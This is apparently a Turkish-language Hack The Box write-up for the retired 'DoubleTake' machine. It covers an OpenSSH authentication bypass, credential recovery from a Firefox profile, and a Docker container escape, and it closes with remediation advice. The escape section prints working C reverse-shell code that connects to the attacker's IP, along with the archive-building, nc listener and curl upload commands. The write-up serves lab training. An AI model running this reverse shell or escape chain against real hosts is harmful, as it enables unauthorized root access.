---
layout: default
title: HTB - DoubleTake
---

<div class="writeup-header">
  <span class="section-index">HACK THE BOX / RETIRED MACHINE</span>
  <h1>DoubleTake<span style="color: var(--accent)">.</span></h1>
  <p>OpenSSH Authentication Bypass · Firefox Credential Extraction · Docker Escape</p>
</div>

<div class="machine-info">
  <div class="info-item">
    <span>PLATFORM</span>
    <strong>Hack The Box</strong>
  </div>
  <div class="info-item">
    <span>OS</span>
    <strong>Linux</strong>
  </div>
  <div class="info-item">
    <span>DIFFICULTY</span>
    <strong class="accent-text">EASY</strong>
  </div>
  <div class="info-item">
    <span>TARGET IP</span>
    <strong>10.129.223.168</strong>
  </div>
</div>

<div class="writeup-content" markdown="1">

## 01 / Keşif ve Ağ Taraması

OpenVPN bağlantısı kurulduktan sonra hedef sistemdeki açık portları ve servisleri tespit etmek için Nmap taraması gerçekleştirildi:

```bash
nmap -sC -sV -p- --min-rate 5000 -oN nmap_initial.txt 10.129.223.168
```

Tarama sonucunda 2 adet açık TCP portu tespit edildi:

| Port | Servis |
|---|---|
| 22/tcp | SSH |
| 80/tcp | HTTP |

---

## 02 / Zafiyet Analizi

Hedef servisler üzerinde yapılan incelemelerde şu bulgulara ulaşıldı:

80. porttaki web uygulaması geçerli kimlik bilgileri olmadan erişime kapalı olduğu için SSH servisi analiz edildi.

OpenSSH 10.6 sürümünün, musl C kütüphanesi kullanan ve PAM desteği olmadan derlenen sistemlerde (Alpine Linux) CVE-2026-123158 (SSHole) kimlik doğrulama atlatma zafiyeti barındırdığı tespit edildi.

Zafiyet kullanılarak Alpine kullanıcısı üzerinden sisteme girildiğinde kök dizindeki `.dockerenv` dosyası ve çekirdek sürümü (`uname -a`) incelenerek ortamın Ubuntu ana makinesi üzerinde çalışan bir Docker konteyneri olduğu doğrulandı.

Konteyner dosya sistemindeki bir Firefox profil dizininde bulunan `logins.json` dosyası analiz edildiğinde Base64 ile kodlanmış Zentara giriş bilgileri (`bob / CorrectHorseBatteryStaple`) tespit edildi.

---

## 03 / İlk Erişim

Tespit edilen kimlik bilgileri ile bob kullanıcısı üzerinden SSH bağlantısı kurularak kullanıcı seviyesinde erişim sağlandı:

```bash
ssh bob@10.129.223.168
```

Düşük yetkili bob kullanıcısı ile oturum açıldı ve kullanıcı bayrağı (`user.txt`) okundu:

```bash
cat user.txt
```

---

## 04 / Yetki Yükseltme

Ana makinede root yetkisine çıkmak için `bob:CorrectHorseBatteryStaple` bilgileriyle 80. porttaki Zentara web arayüzüne giriş yapıldı ve `/status` uç noktasında Docker 29.5.0 sürümünün çalıştığı görüldü.

Docker Engine'in 29.5.1 öncesi sürümlerinde yer alan CVE-2026-41567 zafiyeti nedeniyle `/deploy` uç noktasının arşiv açma işlemi sırasında konteynerdeki `xz` aracını doğrudan root yetkisiyle çalıştırdığı tespit edildi.

`/proc/1/root` dizinine chroot ile geçerek ana makineye ters kabuk (reverse shell) başlatan C kodu (`test.c`) statik olarak derlendi ve `/usr/bin/xz` yolunu hedef alacak şekilde arşivlendi:

```c
#include <unistd.h>
#include <sys/mount.h>
#include <sys/socket.h>
#include <arpa/inet.h>

int main() {
    mount("proc", "/proc", "proc", 0, "");
    chroot("/proc/1/root");
    chdir("/");

    int s = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in sa;
    sa.sin_family = AF_INET;
    sa.sin_port = htons(9007);
    inet_pton(AF_INET, "10.10.15.205", &sa.sin_addr);

    if (connect(s, (struct sockaddr *)&sa, sizeof(sa)) == 0) {
        dup2(s, 0);
        dup2(s, 1);
        dup2(s, 2);
        char *args[] = {"/bin/sh", NULL};
        execve("/bin/sh", args, NULL);
    }

    return 0;
}
```

C kodu statik olarak derlendi ve arşiv içerisine yerleştirildi:

```bash
gcc -static -o xz test.c
mkdir -p usr/bin && cp xz usr/bin/xz
tar -cf dark.tar usr
echo x > t && tar cf - t | xz > trigger.tar.xz
```

Saldırgan makinesinde 9007 portu dinlemeye alındıktan sonra `curl` ile önce `dark.tar`, ardından tetikleyici `trigger.tar.xz` arşivi `/deploy` uç noktasına gönderildi:

```bash
nc -lvnp 9007
```

```bash
curl -u bob:CorrectHorseBatteryStaple -F 'archive=@dark.tar' -F 'workspace=/' http://10.129.223.168/deploy

curl -u bob:CorrectHorseBatteryStaple -F 'archive=@trigger.tar.xz' -F 'workspace=/' http://10.129.223.168/deploy
```

Tetikleme sonrasında ana makinede tam yetkili kabuk (root shell) elde edildi ve root bayrağı okundu:

```bash
id
cd /root
cat root.txt
```

---

## 05 / Güvenlik Önerileri

**Servis Güncellemesi:** CVE-2026-123158 kimlik doğrulama atlatma zafiyetini gidermek için OpenSSH paketi güncel sürüme yükseltilmeli ve gereksiz parola tabanlı SSH girişleri kapatılmalıdır.

**Kimlik Bilgisi Güvenliği:** Konteyner imajları veya kullanıcı profilleri içerisinde düz metin ya da yalnızca Base64 ile kodlanmış parolalar saklanmamalıdır.

**Docker Engine Güncellemesi:** CVE-2026-41567 konteyner kaçışı zafiyetini önlemek için Docker Engine sürümü 29.5.1 veya üzerine güncellenmeli ve arşiv açma işlemleri izole ortamlarda yürütülmelidir.

---

<a href="{{ '/' | relative_url }}">← Ana Sayfaya Dön</a>

</div>
